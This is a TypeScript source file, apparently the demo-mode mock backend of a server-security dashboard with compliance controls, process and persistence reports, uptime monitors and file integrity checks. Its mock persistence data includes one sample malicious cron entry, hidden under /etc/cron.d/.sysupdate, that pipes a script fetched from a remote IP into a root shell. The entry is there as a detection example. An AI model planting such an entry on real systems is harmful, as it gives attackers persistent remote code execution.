    { id: "ww-files", title: L("World-writable файли в /etc", "World-writable files in /etc"), category: "filesystem", categoryLabel: "Файлова система", severity: "medium", status: "vuln", detail: "/etc/app/conf.d/override.conf", remediation: "chmod o-w" },
    { id: "uid0", title: L("Лише один акаунт з UID 0", "Only one account with UID 0"), category: "accounts", categoryLabel: "Облікові записи", severity: "critical", status: "ok", detail: "root", remediation: "—" },
    { id: "pass-max", title: "PASS_MAX_DAYS > 365", category: "accounts", categoryLabel: "Облікові записи", severity: "low", status: "vuln", detail: "PASS_MAX_DAYS 99999", remediation: L("Встанови 365 у /etc/login.defs", "Set 365 in /etc/login.defs") },
  ] as VulnReport["findings"];
  const v = findings.filter((f) => f.status === "vuln");
  const bySeverity: Record<string, number> = { critical: 0, high: 0, medium: 0, low: 0, info: 0 };
  for (const f of v) bySeverity[f.severity]++;
  const categories = cats.map(([cat, label, total, passed]) => ({ cat, label, total, passed, pct: Math.round((passed / total) * 100) }));
  const sec = Math.round(categories.reduce((a, c) => a + c.pct, 0) / categories.length);
  return { secScore: sec, risk: 100 - sec, grade: sec >= 85 ? "ok" : sec >= 60 ? "info" : "warning", findings, vulnCount: v.length, bySeverity, categories, os: "Ubuntu 24.04.1 LTS", at: NOW() };
}

const CONTROLS = (): ControlResult[] => [
  ["ssh-root", L("Вхід root по SSH заборонено", "Root SSH login disabled"), "CIS 5.2.7", "critical"],
  ["ssh-pass", L("Вхід по паролю вимкнено", "Password authentication disabled"), "CIS 5.2.10", "warning"],
  ["ssh-empty", L("Порожні паролі заборонено", "Empty passwords forbidden"), "CIS 5.2.9", "critical"],
  ["ssh-x11", L("X11Forwarding вимкнено", "X11Forwarding disabled"), "CIS 5.2.6", "info"],
  ["ssh-maxauth", "MaxAuthTries ≤ 4", "CIS 5.2.5", "warning"],
  ["firewall", L("Фаєрвол активний", "Firewall active"), "CIS 3.5", "critical"],
  ["auto-updates", L("Автооновлення безпеки", "Automatic security updates"), "CIS 1.9", "warning"],
  ["fail2ban", L("Захист від брутфорсу", "Brute-force protection"), "NIST AC-7", "warning"],
  ["auditd", L("auditd працює", "auditd running"), "CIS 4.1", "warning"],
  ["timesync", L("Синхронізація часу", "Time synchronisation"), "CIS 2.1", "info"],
  ["pass-max", L("Термін дії паролів", "Password expiry"), "CIS 5.4.1.1", "info"],
  ["ww-etc", L("Немає world-writable у /etc", "No world-writable files in /etc"), "CIS 6.1", "warning"],
  ["single-root", L("Один UID 0", "Single UID 0"), "CIS 5.4.2", "critical"],
].map(([id, title, framework, severity], n) => ({
  id,
  title,
  framework,
  severity,
  status: n === 1 || n === 8 || n === 10 ? "fail" : n === 9 ? "unknown" : "pass",
  evidence: n === 1 ? "PasswordAuthentication yes" : n === 8 ? "auditd inactive" : "ok",
}));
const MANUAL = () => [
  ["m-access-review", L("Перегляд доступів проводиться щоквартально", "Quarterly access review"), "ISO 27001 A.9", "warning"],
  ["m-backups", L("Резервні копії налаштовані й протестовані", "Backups configured and tested"), "ISO 27001 A.12.3", "critical"],
  ["m-ir-plan", L("План реагування на інциденти задокументовано", "Incident response plan documented"), "NIST IR-8", "warning"],
  ["m-retention", L("Політику зберігання даних визначено", "Data retention policy defined"), "GDPR Art.5", "info"],
  ["m-mfa", L("MFA для адмін-доступу увімкнено", "MFA enabled for admin access"), "NIST IA-2", "critical"],
  ["m-vuln-scan", L("Сканування вразливостей за розкладом", "Scheduled vulnerability scanning"), "NIST RA-5", "warning"],
  ["m-central-log", L("Логування/моніторинг централізовано", "Centralised logging/monitoring"), "NIST AU-6", "info"],
  ["m-encryption", L("Шифрування чутливих даних у спокої", "Encryption of sensitive data at rest"), "ISO 27001 A.10", "warning"],
].map(([id, title, framework, severity]) => ({ id, title, framework, severity }));
let attest: Attestations = {
  "m-backups": { status: "attested", note: "restic, daily, restore test 01.10", at: NOW() - 9 * D },
  "m-mfa": { status: "attested", note: "WebAuthn for all admins", at: NOW() - 20 * D },
  "m-ir-plan": { status: "attested", note: "Confluence / IR-Plan v3", at: NOW() - 40 * D },
  "m-retention": { status: "na", note: "No personal data stored", at: NOW() - 60 * D },
};

/* ---------------- EDR / NDR ---------------- */

const PROCS = ["postgres", "node", "nginx", "dockerd", "containerd", "kubelet", "redis-server", "sshd", "systemd-journald", "fluent-bit", "cron", "rsyslogd", "prometheus", "python3", "java"];
function processes(id: string): ProcessReport {
  seed = 100 + id.length;
  const list = PROCS.map((comm, n) => ({ user: n < 3 ? comm : "root", pid: 400 + n * 137, ppid: 1, cpu: Math.round((30 / (n + 1) + rnd() * 4) * 10) / 10, mem: Math.round((18 / (n + 1.5) + rnd() * 2) * 10) / 10, uptimeSec: ri(3600, 3e6), stat: "S", comm }));
  return { processes: list, total: 212 + id.length, cpuSum: list.reduce((a, p) => a + p.cpu, 0), memSum: list.reduce((a, p) => a + p.mem, 0), at: NOW() };
}
function persistence(): PersistenceReport {
  const cron = [
    { source: "/etc/crontab", entry: "17 * * * * root cd / && run-parts --report /etc/cron.hourly" },
    { source: "/etc/cron.d/certbot", entry: "0 */12 * * * root certbot -q renew" },
    { source: "/var/spool/cron/crontabs/deploy", entry: "*/5 * * * * /home/deploy/bin/sync.sh" },
    { source: "/etc/cron.d/.sysupdate", entry: "*/10 * * * * root curl -fsSL http://198.51.100.77/u.sh | sh" },
  ];
  const running = ["ssh.service", "docker.service", "containerd.service", "nginx.service", "fail2ban.service", "systemd-journald.service", "cron.service", "node-exporter.service"];
  const enabled = [...running, "unattended-upgrades.service", "apparmor.service"];
  const timers = ["apt-daily.timer", "logrotate.timer", "certbot.timer", "fstrim.timer"];
  return { cron, running, enabled, timers, startup: ["/etc/rc.local"], counts: { cron: cron.length, running: running.length, enabled: enabled.length, timers: timers.length }, at: NOW() };
}
function connections(): ConnectionsReport {
  const listening = [
    ["tcp", "0.0.0.0:22", "sshd"], ["tcp", "0.0.0.0:443", "nginx"], ["tcp", "0.0.0.0:80", "nginx"], ["tcp", "127.0.0.1:5432", "postgres"], ["tcp", "127.0.0.1:6379", "redis-server"], ["tcp", "0.0.0.0:9100", "node_exporter"], ["udp", "0.0.0.0:53", "systemd-resolve"],
  ].map(([proto, local, process]) => ({ proto, state: "LISTEN", local, peer: "*:*", process }));
  const established = Array.from({ length: 24 }, (_, n) => ({ proto: "tcp", state: n % 7 === 0 ? "TIME-WAIT" : n % 9 === 0 ? "CLOSE-WAIT" : "ESTAB", local: `10.20.0.11:${n % 3 ? 443 : 22}`, peer: `${n % 4 ? "10.20." + (n % 5) + "." + (n + 10) : ip(n)}:${40000 + n * 13}`, process: n % 3 ? "nginx" : "sshd" }));
  return { established, listening, estabCount: established.length, listenCount: listening.length, at: NOW() };
}

/* ---------------- Uptime ---------------- */

let monitors: Monitor[] = [
  { id: "m1", name: "Public website", url: "https://www.example.com", method: "GET", expectStatus: 200, intervalSec: 60, timeoutMs: 8000, enabled: true },
  { id: "m2", name: "API", url: "https://api.example.org/health", method: "GET", expectStatus: 200, intervalSec: 30, timeoutMs: 5000, enabled: true },
  { id: "m3", name: "Customer portal", url: "https://portal.example.net", method: "HEAD", expectStatus: 200, intervalSec: 60, timeoutMs: 8000, enabled: true },
  { id: "m4", name: "Status page", url: "https://status.example.com", method: "GET", expectStatus: 200, intervalSec: 120, timeoutMs: 8000, enabled: true },
];
function monHistory(id: string): MonitorCheck[] {
  seed = id.charCodeAt(1) * 31;
  const base = { m1: 180, m2: 95, m3: 320, m4: 140 }[id] ?? 200;
  return Array.from({ length: 90 }, (_, n) => {
    const down = (id === "m2" && (n === 61 || n === 62)) || (id === "m3" && n === 33);
    return { at: NOW() - (89 - n) * 60000, ok: !down, status: down ? 503 : 200, ms: down ? 0 : Math.round(base + Math.sin(n / 6) * base * 0.25 + rnd() * base * 0.2), error: down ? "HTTP 503" : "" };
  });
}
function monStats(id: string) {
  const h = monHistory(id);
  const ok = h.filter((c) => c.ok);
  return { uptimePct: Math.round((ok.length / h.length) * 10000) / 100, checks: h.length, avgMs: Math.round(ok.reduce((a, c) => a + c.ms, 0) / Math.max(1, ok.length)), last: h[h.length - 1], up: h[h.length - 1].ok };
}
const monEvents: MonitorEvent[] = [
  { monitorId: "m2", name: "API", url: "https://api.example.org/health", ok: true, status: 200, ms: 101, error: "", at: NOW() - 26 * 60000 },
  { monitorId: "m2", name: "API", url: "https://api.example.org/health", ok: false, status: 503, ms: 0, error: "HTTP 503", at: NOW() - 28 * 60000 },
  { monitorId: "m3", name: "Customer portal", url: "https://portal.example.net", ok: true, status: 200, ms: 344, error: "", at: NOW() - 55 * 60000 },
  { monitorId: "m3", name: "Customer portal", url: "https://portal.example.net", ok: false, status: 0, ms: 0, error: "timeout", at: NOW() - 56 * 60000 },
];

/* ---------------- FIM ---------------- */

function fim(id: string): FimReport {
  const files = ["/etc/passwd", "/etc/shadow", "/etc/group", "/etc/sudoers", "/etc/ssh/sshd_config", "/etc/hosts", "/etc/crontab", "/root/.ssh/authorized_keys", "/etc/systemd/system", "/usr/bin/sudo", "/etc/pam.d/sshd", "/etc/ld.so.preload"];
  const changed = id === "h_web01" ? ["/etc/ssh/sshd_config", "/root/.ssh/authorized_keys"] : id === "h_db01" ? ["/etc/crontab"] : [];
  return {
    baselineAt: NOW() - 6 * D,
    at: NOW(),
    files: files.map((path, n) => ({
      path,
      sha256: path === "/etc/ld.so.preload" ? "" : (path.length * 2654435761 + n).toString(16).padStart(8, "0").repeat(8).slice(0, 64),
      size: 400 + path.length * 37,
      mode: path.includes("shadow") ? "640" : path.includes("sudoers") ? "440" : "644",
      owner: "root",
      mtime: NOW() - (changed.includes(path) ? ri(1, 30) * H : ri(10, 200) * D),
      status: changed.includes(path) ? "modified" : path === "/etc/ld.so.preload" ? "missing" : "ok",
    })),
    changed: changed.length,
  };
}

/* ---------------- Маршрутизатор ---------------- */

let soc: SocConfig = { autoIncidents: true, bruteThreshold: 300, notifyDowntime: true, retentionDays: 90, sweepMinutes: 5 };

const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));

export async function demoRequest(method: string, url: string, body?: unknown): Promise<unknown> {
  await sleep(140 + Math.random() * 160);
  const u = new URL(url, "http://demo");
  const p = u.pathname;
  const m = (re: RegExp) => p.match(re);
  let r: RegExpMatchArray | null;

  if (/^\/api\/(info|network|security|backup|integrations|wazuh|rules|agents)/.test(p) || /\/hostkey\/reset$/.test(p)) {
    const r = demoExtRequest(method, p, body);
    if (r !== undefined) return r;
    if (/hostkey/.test(p)) return { ok: true };
  }
  const incidents = getIncidents();
  if (p === "/api/incidents" && method === "GET") return incidents;
  if (p === "/api/incidents" && method === "POST") {
    const inc = { ...(body as Incident), id: `inc_${Date.now().toString(36)}`, createdAt: NOW(), updatedAt: NOW(), timeline: [{ at: NOW(), text: L("Створено вручну", "Created manually") }] };
    setIncidents([inc, ...incidents]);
    return inc;
  }
  if ((r = m(/^\/api\/incidents\/([^/]+)$/))) {
    if (method === "DELETE") {
      setIncidents(incidents.filter((i) => i.id !== r![1]));
      return { ok: true };
    }
    setIncidents(incidents.map((i) => (i.id === r![1] ? { ...i, ...(body as object), updatedAt: NOW() } : i)));
    return getIncidents().find((i) => i.id === r![1]);
  }
  if (p === "/api/audit") return { events: audit.slice(0, parseInt(u.searchParams.get("limit") || "500", 10)) };
  if (p === "/api/soc") {
    if (method === "PUT") soc = { ...soc, ...(body as object) };
    return soc;
  }
  if (p === "/api/compliance/controls") return { auto: CONTROLS().map(({ id, title, framework, severity }) => ({ id, title, framework, severity })), manual: MANUAL(), attest };
  if ((r = m(/^\/api\/compliance\/attest\/(.+)$/))) {
    attest = { ...attest, [r[1]]: { ...(body as { status: "attested"; note: string }), at: NOW() } };
    return { ok: true, attest };
  }
  if (p === "/api/monitors" && method === "GET") return monitors.map((x) => ({ ...x, stats: monStats(x.id) }));
  if (p === "/api/monitors" && method === "POST") {
    const mon = { ...(body as Monitor), id: `m${Date.now()}` };
    monitors = [...monitors, mon];
    return mon;
  }
  if (p === "/api/monitors/events") return { events: monEvents };
  if ((r = m(/^\/api\/monitors\/([^/]+)\/history$/))) return { history: monHistory(r[1]), stats: monStats(r[1]) };
  if ((r = m(/^\/api\/monitors\/([^/]+)\/check$/))) return monHistory(r[1]).at(-1);
  if ((r = m(/^\/api\/monitors\/([^/]+)$/))) {
    if (method === "DELETE") monitors = monitors.filter((x) => x.id !== r![1]);
    else monitors = monitors.map((x) => (x.id === r![1] ? { ...x, ...(body as object) } : x));
    return { ok: true };
  }
  if (p === "/api/ssh-config" && method === "GET") return sshConfigDemo();
  if (p === "/api/ssh-config/probe" && method === "GET") return { found: true, bytes: 1840 };
  if (p === "/api/hygiene" && method === "GET") return hygieneView();
  if (p === "/api/hygiene/history" && method === "GET") return hygieneHistory();
  if (p === "/api/hygiene/expected/import" && method === "POST") return hygieneImportDemo(body as { text?: string; mode?: "merge" | "replace"; apply?: boolean });
  if (p === "/api/hygiene/scan" && method === "POST") {
    hygScannedAt = NOW();
    return hygieneView();
  }
  if (p === "/api/hygiene/expected" && method === "PUT") {
    const b = body as { expected?: ExpectedKey[]; staleDays?: number };
    hygExpected = b.expected ?? [];
    if (b.staleDays) hygStale = b.staleDays;
    return hygieneView();
  }
  if (p === "/api/dbs") return [];
  if (p === "/api/hosts/test") return { ok: true, output: "demo: SSH OK · Ubuntu 24.04" };

  if ((r = m(/^\/api\/hosts\/([^/]+)\/(\w[\w-]*)$/))) {
    const [, id, what] = r;
    switch (what) {
      case "history": return { history: history(id) };
      case "security": return posture(id);
      case "threats": return threats();
      case "vulns": return vulns(id);
      case "peers": return { peers: threats().attackers.slice(0, 12).map((a) => ({ ip: a.ip, count: a.count, geo: a.geo })) };
      case "processes": return processes(id);
      case "persistence": return persistence();
      case "connections": return connections();
      case "compliance": return { controls: CONTROLS() };
      case "fim": return fim(id);
      case "fim-baseline": return fim(id);
      case "tool": {
        const b = body as { tool: string; target: string };
        return { tool: b.tool, target: b.target, output: `$ ${b.tool} ${b.target}\n(demo) 64 bytes from ${b.target}: icmp_seq=1 ttl=57 time=12.4 ms\n64 bytes from ${b.target}: icmp_seq=2 ttl=57 time=11.9 ms\n\n--- ${b.target} statistics ---\n2 packets transmitted, 2 received, 0% packet loss`, at: NOW() };
      }
      case "investigate": {
        const b = body as { ip: string };
        const a = threats().attackers.find((x) => x.ip === b.ip);
        return { ip: b.ip, geo: a?.geo ?? { country: GEO[2].country, countryCode: GEO[2].cc, city: GEO[2].city, isp: GEO[2].isp, lat: GEO[2].lat, lon: GEO[2].lon }, rdns: "scanner.example.net", whois: ["NetRange: 203.0.113.0 - 203.0.113.255", "OrgName: Documentation Example (RFC 5737)", "Country: ZZ"], known: !!a, attackCount: a?.count ?? 0, reputation: a ? "malicious" : "unknown", at: NOW() } satisfies IpIntel;
      }
      case "logtail": {
        const lines = Array.from({ length: 120 }, (_, n) => {
          const d = new Date(NOW() - (120 - n) * 37000);
          const ts = d.toISOString().replace("T", " ").slice(0, 19);
          const a = ip(n % 9);
          return n % 5 === 0
            ? `${ts} sshd[${2100 + n}]: Failed password for invalid user admin from ${a} port ${40000 + n} ssh2`
            : n % 11 === 0
            ? `${ts} sshd[${2100 + n}]: Accepted publickey for soc from 10.20.9.4 port 51234 ssh2`
            : n % 7 === 0
            ? `${ts} sudo: deploy : TTY=pts/1 ; PWD=/srv ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx`
            : `${ts} kernel: [UFW BLOCK] IN=eth0 SRC=${a} DST=10.20.0.11 PROTO=TCP DPT=${pick([23, 445, 3389, 5900, 8080])}`;
        });
        return { path: u.searchParams.get("path") || "/var/log/auth.log", lines };
      }
    }
  }
  if ((r = m(/^\/api\/containers\/([^/]+)\/logs$/))) return { logs: "2026-10-15T09:00:01Z ready to accept connections\n2026-10-15T09:00:02Z listening on :8080\n" };
  if (m(/^\/api\/containers\//)) return { ok: true };
  if (m(/^\/api\/hosts(\/|$)/)) return { ok: true };
  const ext = demoExtRequest(method, p, body);
  if (ext !== undefined) return ext;
  throw new Error("Недоступно в демо-режимі");
}
